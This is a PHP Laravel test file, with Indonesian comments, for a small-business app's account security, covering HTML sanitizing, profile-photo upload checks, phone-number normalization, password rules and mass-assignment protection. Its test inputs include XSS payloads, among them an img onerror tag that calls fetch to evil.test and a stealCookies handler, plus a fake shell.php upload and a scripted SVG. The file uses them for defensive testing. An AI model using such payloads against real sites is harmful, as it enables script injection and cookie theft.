<?php

namespace Tests\Feature;

use App\Http\Requests\Auth\UpdateProfilePhotoRequest;
use App\Models\UmkmProfile;
use App\Models\User;
use App\Support\InputSanitizer;
use App\Support\PhoneFormatter;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Hash;
use Illuminate\Support\Facades\Storage;
use Illuminate\Support\Facades\Validator;
use Tests\TestCase;

class AccountSecurityValidationTest extends TestCase
{
    use RefreshDatabase;

    // UT-SEC-01: Tag <script> dibersihkan dari teks input catatan
    public function test_input_sanitizer_strips_script_tags_from_notes(): void
    {
        $dirty = "Tolong kemas ayam rapi <script>alert('XSS')</script> sebelum jam 06.00.";
        $clean = InputSanitizer::sanitize($dirty);

        $this->assertStringNotContainsString('<script', strtolower($clean));
        $this->assertStringNotContainsString('alert(', $clean);
        $this->assertSame('Tolong kemas ayam rapi sebelum jam 06.00.', $clean);
    }

    // UT-SEC-02: Atribut onerror/onload berbahaya dibersihkan
    public function test_input_sanitizer_removes_inline_event_handlers(): void
    {
        $dirty = '<img src="x" onerror="fetch(\'https://evil.test\')" onload=stealCookies()>Catatan dapur bersih.';
        $clean = InputSanitizer::sanitize($dirty);

        $this->assertStringNotContainsString('onerror', strtolower($clean));
        $this->assertStringNotContainsString('onload', strtolower($clean));
        $this->assertStringNotContainsString('<img', strtolower($clean));
        $this->assertSame('Catatan dapur bersih.', $clean);
    }

    // UT-SEC-03: Teks normal & tanda baca tetap utuh setelah sanitasi
    public function test_input_sanitizer_preserves_normal_indonesian_text_and_punctuation(): void
    {
        $normal = 'Kirim ayam segar Grade A, bersih & halal (05.30 WIB) - 100% aman!';
        $clean = InputSanitizer::sanitize($normal);

        $this->assertSame($normal, $clean);
    }

    // UT-SEC-04: File JPEG < 2MB lolos validasi media
    public function test_media_validator_accepts_valid_jpeg_file_under_2mb(): void
    {
        $requestRules = (new UpdateProfilePhotoRequest)->rules();
        $jpegFile = UploadedFile::fake()->image('avatar.jpg', 400, 400)->size(512);

        $validator = Validator::make(['photo' => $jpegFile], $requestRules);

        $this->assertFalse($validator->fails());
    }

    // UT-SEC-05: File PNG < 2MB lolos validasi media
    public function test_media_validator_accepts_valid_png_file_under_2mb(): void
    {
        $requestRules = (new UpdateProfilePhotoRequest)->rules();
        $pngFile = UploadedFile::fake()->image('avatar.png', 400, 400)->size(512);

        $validator = Validator::make(['photo' => $pngFile], $requestRules);

        $this->assertFalse($validator->fails());
    }

    // UT-SEC-06: File > 2MB ditolak validator ukuran
    public function test_media_validator_rejects_file_exceeding_two_megabytes(): void
    {
        $requestRules = (new UpdateProfilePhotoRequest)->rules();
        $oversizedFile = UploadedFile::fake()->image('oversized.jpg', 1200, 1200)->size(2560);

        $validator = Validator::make(['photo' => $oversizedFile], $requestRules);

        $this->assertTrue($validator->fails());
        $this->assertArrayHasKey('photo', $validator->errors()->toArray());
    }

    // UT-SEC-07: File berekstensi/konten PHP/EXE ditolak
    public function test_media_validator_rejects_executable_or_php_files(): void
    {
        $requestRules = (new UpdateProfilePhotoRequest)->rules();

        $phpFile = UploadedFile::fake()->createWithContent('shell.php', '<?php echo "not-an-image"; ?>');
        $phpValidator = Validator::make(['photo' => $phpFile], $requestRules);
        $this->assertTrue($phpValidator->fails());
        $this->assertArrayHasKey('photo', $phpValidator->errors()->toArray());

        $exeFile = UploadedFile::fake()->create('payload.exe', 100, 'application/x-msdownload');
        $exeValidator = Validator::make(['photo' => $exeFile], $requestRules);
        $this->assertTrue($exeValidator->fails());
        $this->assertArrayHasKey('photo', $exeValidator->errors()->toArray());
    }

    // UT-SEC-08: File SVG tidak diizinkan untuk foto profil
    public function test_media_validator_rejects_svg_files_with_embedded_scripts(): void
    {
        $requestRules = (new UpdateProfilePhotoRequest)->rules();
        $svgFile = UploadedFile::fake()->createWithContent(
            'xss.svg',
            '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'
        );

        $validator = Validator::make(['photo' => $svgFile], $requestRules);

        $this->assertTrue($validator->fails());
        $this->assertArrayHasKey('photo', $validator->errors()->toArray());
    }

    // UT-SEC-09: Format nomor WA dinormalisasi/divalidasi konsisten
    public function test_phone_formatter_normalizes_indonesian_whatsapp_number(): void
    {
        $this->assertSame('081234567890', PhoneFormatter::normalize('+62 812-3456-7890'));
        $this->assertSame('081234567890', PhoneFormatter::normalize('6281234567890'));
        $this->assertSame('081234567890', PhoneFormatter::normalize('0812 3456 7890'));

        $umkmUser = User::factory()->create(['role' => 'umkm', 'status' => 'active']);
        $response = $this->actingAs($umkmUser)->put(route('umkm.account.update'), [
            'email' => $umkmUser->email,
            'business_name' => 'Warung Normalisasi WA',
            'owner_name' => 'Budi Santoso',
            'phone' => '+62 812-3456-7890',
            'address' => 'Jl. Veteran No. 10, Malang',
        ]);

        $response->assertRedirect(route('umkm.account.edit'));
        $this->assertSame('081234567890', $umkmUser->umkmProfile()->firstOrFail()->phone);
    }

    // UT-SEC-10: Nomor WA berisi huruf atau terlalu pendek ditolak
    public function test_phone_formatter_rejects_letters_or_too_short_digits(): void
    {
        $umkmUser = User::factory()->create(['role' => 'umkm', 'status' => 'active']);

        $lettersResponse = $this->actingAs($umkmUser)->put(route('umkm.account.update'), [
            'email' => $umkmUser->email,
            'business_name' => 'Warung Uji Telepon',
            'owner_name' => 'Budi Santoso',
            'phone' => '0812abcd5678',
            'address' => 'Jl. Veteran No. 10, Malang',
        ]);
        $lettersResponse->assertSessionHasErrors(['phone']);

        $shortResponse = $this->actingAs($umkmUser)->put(route('umkm.account.update'), [
            'email' => $umkmUser->email,
            'business_name' => 'Warung Uji Telepon',
            'owner_name' => 'Budi Santoso',
            'phone' => '08123',
            'address' => 'Jl. Veteran No. 10, Malang',
        ]);
        $shortResponse->assertSessionHasErrors(['phone']);
    }

    // UT-SEC-11: Password di bawah batas panjang minimum ditolak
    public function test_password_policy_rejects_weak_short_passwords(): void
    {
        $user = User::factory()->create([
            'role' => 'umkm',
            'status' => 'active',
            'password' => Hash::make('oldsecret123'),
        ]);

        $response = $this->actingAs($user)->put(route('umkm.account.password.update'), [
            'current_password' => 'oldsecret123',
            'password' => '12345',
            'password_confirmation' => '12345',
        ]);

        $response->assertSessionHasErrors(['password']);
        $this->assertTrue(Hash::check('oldsecret123', $user->fresh()->password));
    }

    // UT-SEC-12: Hash password lama wajib cocok sebelum diganti
    public function test_password_update_verifies_current_hash_before_replacing(): void
    {
        $user = User::factory()->create([
            'role' => 'umkm',
            'status' => 'active',
            'password' => Hash::make('currentValidPass123'),
        ]);

        $wrongCurrentResponse = $this->actingAs($user)->put(route('umkm.account.password.update'), [
            'current_password' => 'wrongPassword999',
            'password' => 'newSecurePass456',
            'password_confirmation' => 'newSecurePass456',
        ]);

        $wrongCurrentResponse->assertSessionHasErrors(['current_password']);
        $this->assertTrue(Hash::check('currentValidPass123', $user->fresh()->password));

        $validResponse = $this->actingAs($user)->put(route('umkm.account.password.update'), [
            'current_password' => 'currentValidPass123',
            'password' => 'newSecurePass456',
            'password_confirmation' => 'newSecurePass456',
        ]);

        $validResponse->assertRedirect(route('umkm.account.edit'));
        $this->assertTrue(Hash::check('newSecurePass456', $user->fresh()->password));
    }

    // UT-SEC-13: Atribut role/is_admin tidak mass-assignable
    public function test_user_model_fillable_excludes_sensitive_role_and_is_admin(): void
    {
        $user = User::factory()->create([
            'role' => 'umkm',
            'status' => 'active',
        ]);

        UmkmProfile::create([
            'user_id' => $user->id,
            'business_name' => 'Warung Aman',
            'owner_name' => 'Budi',
            'phone' => '081234567890',
            'address' => 'Jl. Aman No. 1',
        ]);

        $this->assertNotContains('is_admin', $user->getFillable());

        // Mass assignment pada user yang sudah ada tidak boleh menaikkan role atau mengisi is_admin
        $user->update([
            'role' => 'admin',
            'is_admin' => true,
        ]);

        $freshUser = $user->fresh();
        $this->assertSame('umkm', $freshUser->role);
        $this->assertNull($freshUser->is_admin);

        // Request HTTP yang menyisipkan role=admin juga diabaikan
        $this->actingAs($user)->put(route('umkm.account.update'), [
            'email' => $user->email,
            'business_name' => 'Warung Aman Updated',
            'owner_name' => 'Budi',
            'phone' => '081234567890',
            'address' => 'Jl. Aman No. 1',
            'role' => 'admin',
            'is_admin' => true,
        ])->assertRedirect(route('umkm.account.edit'));

        $this->assertSame('umkm', $user->fresh()->role);
    }

    // UT-SEC-14: Menghapus foto saat null/kosong tidak memicu error
    public function test_deleting_non_existent_photo_succeeds_idempotently(): void
    {
        Storage::fake('public');

        $user = User::factory()->create([
            'role' => 'umkm',
            'status' => 'active',
            'profile_photo_path' => null,
        ]);

        $response = $this->actingAs($user)->delete(route('umkm.account.photo.destroy'));

        $response->assertRedirect(route('umkm.account.edit'));
        $response->assertSessionHas('success', 'Foto profil akun berhasil dihapus.');
        $this->assertNull($user->fresh()->profile_photo_path);
    }
}
